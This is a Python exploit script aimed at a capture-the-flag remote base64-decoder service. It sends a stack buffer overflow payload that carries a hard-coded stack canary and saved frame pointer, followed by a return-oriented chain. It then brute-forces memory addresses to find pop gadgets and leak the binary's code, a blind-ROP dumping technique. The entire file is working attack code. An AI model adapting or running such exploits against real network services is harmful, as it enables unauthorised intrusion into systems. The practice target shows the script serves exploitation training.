#!/usr/bin/env python3
import base64
import socket
import struct
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10234
OFF = 520
CANARY = bytes.fromhex("00ab31cca2ee43db")
RBP = 0x00007FFFF81869B0
STOP = 0x400D44
MAIN = 0x400D00


def recv_prompt(sock):
    data = b""
    sock.settimeout(6)
    while b"Please enter your base 64 string:" not in data:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data += chunk
    return data


def query(chain, timeout=0.45):
    payload = b"A" * OFF + CANARY + struct.pack("<Q", RBP) + b"".join(struct.pack("<Q", x) for x in chain)
    try:
        with socket.create_connection((HOST, PORT), timeout=6) as sock:
            recv_prompt(sock)
            sock.sendall(base64.b64encode(payload) + b"\n")
            sock.settimeout(timeout)
            data = b""
            while True:
                try:
                    chunk = sock.recv(8192)
                except socket.timeout:
                    break
                if not chunk:
                    break
                data += chunk
                time.sleep(0.01)
            return data
    except Exception:
        return b""


def normal(data):
    return b"Thank you for using remote base64 decoder!" in data


def main():
    print("sanity", normal(query([STOP], timeout=0.8)), flush=True)
    pop_candidates = []
    ranges = [(0x400900, 0x400A80), (0x400C80, 0x400E80), (0x400E80, 0x401080)]
    for lo, hi in ranges:
      for addr in range(lo, hi):
        data = query([addr, 0x4141414141414141, STOP], timeout=0.12)
        if normal(data):
            print(f"pop-like {addr:#x}", flush=True)
            pop_candidates.append(addr)
    print("pop_candidates", [hex(x) for x in pop_candidates[:20]], flush=True)
    for pop in pop_candidates[:10]:
        print(f"scan funcs with pop {pop:#x}", flush=True)
        for func in range(0x400560, 0x400980, 0x10):
            data = query([pop, 0x400000, func, STOP], timeout=0.55)
            if b"\x7fELF" in data or len(data) > 600 or normal(data):
                tail = data[-180:].decode("latin1", errors="replace").replace("\n", "|")
                has_elf = b"\x7fELF" in data
                print(f"func {func:#x} len={len(data)} elf={has_elf} normal={normal(data)} tail={tail}", flush=True)


if __name__ == "__main__":
    main()
